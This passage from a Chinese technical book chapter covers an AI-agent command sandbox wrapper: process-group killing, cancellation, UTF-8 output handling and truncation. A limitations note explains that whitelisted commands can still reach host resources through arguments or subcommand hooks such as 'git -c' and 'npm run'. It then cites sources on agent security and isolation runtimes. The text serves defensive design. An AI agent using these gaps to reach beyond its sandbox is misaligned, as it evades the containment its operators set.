2. **POSIX 进程组强杀 + 管道销毁，杜绝孙子进程卡死超时**（第 104、117–132、151–155、180–183 行）：如果只调用 `child.kill("SIGKILL")`，当子进程又派生出持有同一 `stdout`/`stderr` 管道句柄的孙子进程时，父进程退出后 `close` 事件会一直挂起、超时形同虚设。代码在 POSIX 平台设置 `detached: true` 让子进程成为独立进程组组长，触发超时或取消时通过 `process.kill(-child.pid, "SIGKILL")` 一次性端掉整个进程组，并立刻调用 `child.stdout.destroy()` / `child.stderr.destroy()` 切断残留管道与结算 Promise，确保绝不越过墙上时钟超时线。
3. **`AbortSignal` 走同一条强杀路径，无缝兑现第 2 章取消契约**（第 87–96、144–149 行）：当外层 Harness 触发用户取消、总预算耗尽或上层任务中止时，`signal` 与超时共用同一套 `killTree()` + `finish(null)` 清理逻辑，并在退出时移除事件监听器防止内存泄漏，返回 `aborted: true`。
4. **`StringDecoder("utf8")` 防中文跨块乱码 + `truncated` 显式反馈**（第 107–108、139–140、157–168 行）：直接对每个 `Buffer` 分片调用 `slice.toString("utf8")` 时，一旦多字节 UTF-8 中文字符恰好横跨两个 `stdout` 数据块边界，就会被腰斩成替换乱码（`U+FFFD`）；改用 `StringDecoder("utf8")` 持续缓冲未完整字节并在 `finish` 中 `.end()` 收尾即可规避这一经典陷阱。输出触及字节硬顶（默认 `32_768 bytes`）后置位 `truncated: true` 停止追加；上层调用方或工具适配层应把这一截断标记清晰透传给模型，引导模型改用 `head`、过滤关键词或落盘读取（呼应第 5 章的文件系统范式），而不是拿着半截输出盲目瞎猜。

> **失效边界**：再次重申，`LocalRestrictedSandbox` 的 `isolationLevel` 是 `"process_restricted"`——它的定位是**本地受控环境的受信命令包装器与自动化测试替身，而非 OS 文件系统监狱**。因为它依然运行在宿主机 OS UID 权限之下，无法阻挡白名单命令通过参数（如 `cat /etc/hosts`）或子命令钩子（如 `git -c`、`npm run`）访问宿主资源。只要你的产品面向多租户用户，或允许 Agent 执行不可信输入驱动的任意脚本，上线时就必须将 `SandboxProvider` 背后的实现替换为基于 Firecracker MicroVM、gVisor 或强 OS 沙箱的隔离运行时，并叠加 6.4 节的 TLS 终结型出站代理凭证注入与 Default-Deny 网络策略。

至此，第二部分从上下文、工具、记忆文件系统到执行沙箱，已经把单个 Agent 运转所需的“感知、记忆与手脚”全部装配完毕。当单个 Agent 面临跨越数小时的长程流程、多角色协作分工与进程崩溃恢复时，一套简单的**有界 Agent 循环**就不够用了——下一部分，我们将进入编排架构与持久化运行时的核心深水区。

---

## 本章参考与出处

[1] OWASP GenAI Security Project (2025-12-09). *OWASP Top 10 for Agentic Applications for 2026*. https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/ — 发布于 2025 年 12 月，定义包含 ASI05（Unexpected Code Execution）在内的自主 Agent 十大安全风险分类。

[2] Simon Willison (2025-06-16). *The lethal trifecta for AI agents: private data, untrusted content, and external communication*. https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/ — 阐述私有数据、不可信内容与外部通信三者共存时导致静默数据外泄的安全威胁模型。

[3] Edoardo Debenedetti, Ilia Shumailov, Nicholas Carlini, Florian Tramèr et al. (2025-03-24). *Defeating Prompt Injections by Design*. https://arxiv.org/abs/2503.18813 — 剖析 LLM 控制流与数据流混杂导致间接 Prompt 注入的本质，并提出基于能力隔离的 CaMeL 防御架构。

[4] Anthropic (2025). *Code execution with MCP for efficient agents*. https://www.anthropic.com/research/code-execution-with-mcp — 阐述让 Agent 在代码执行环境中按需组合工具与过滤中间结果以显著降低上下文消耗的工程范式。

[5] Cloudflare (2025/2026). *Code Mode: the better way to use MCP* (https://blog.cloudflare.com/code-mode/) & *Code Mode: give agents an entire API in 1,000 tokens* (https://blog.cloudflare.com/code-mode-mcp/) — 展示将 2,500+ API 端点折叠为 `search()` 与 `execute()` 约 1,000 tokens，并通过轻量动态沙箱执行 TypeScript 代码的实践。

[6] Google. *gVisor*. https://github.com/gvisor/gvisor — Go 编写的用户态应用内核，通过拦截容器系统调用降低共享宿主机内核的逃逸风险。

[7] Modal. *Sandbox Security and Isolation — Modal Docs*. https://modal.com/docs/guide/sandbox-security-and-isolation — 官方架构文档，说明 Modal Sandboxes 依托 gVisor 在用户态处理系统调用以强化隔离，并与 Modal 弹性 GPU 算力工作负载协同运行。

[8] Alexandru Agache et al. / AWS (USENIX NSDI 2020). *Firecracker: Lightweight Virtualization for Serverless Applications*. https://www.usenix.org/conference/nsdi20/presentation/agache （开源代码：https://github.com/firecracker-microvm/firecracker ）— 提出基于 KVM 的轻量级 MicroVM 虚拟化架构，提供独立 Linux 内核硬件隔离与亚秒级冷启动。

[9] E2B. *Open-Source Firecracker Sandbox Runtime*. https://github.com/e2b-dev/e2b — 基于 Firecracker MicroVM 的开源代码执行沙箱运行时。

[10] Daytona. *Elastic Sandbox & Dev Workspace Infrastructure*. https://github.com/daytonaio/daytona — 面向持久化多语言研发工作空间与代码执行的弹性沙箱基础设施。

[11] E2B. *Sandbox Persistence — E2B Docs*. https://docs.e2b.dev/sandbox/persistence — 官方持久化文档，说明暂停/恢复（Pause/Resume）对文件系统与内存状态的保留机制、保留期及使用约束。

[12] Daytona. *Isolation — Daytona Docs*. https://www.daytona.io/docs/en/isolation/ — 官方隔离架构文档，说明 Daytona 默认提供高速 OCI/Linux 容器工作空间，并按需提供基于硬件虚拟化、独立内核的 VM Sandboxes。
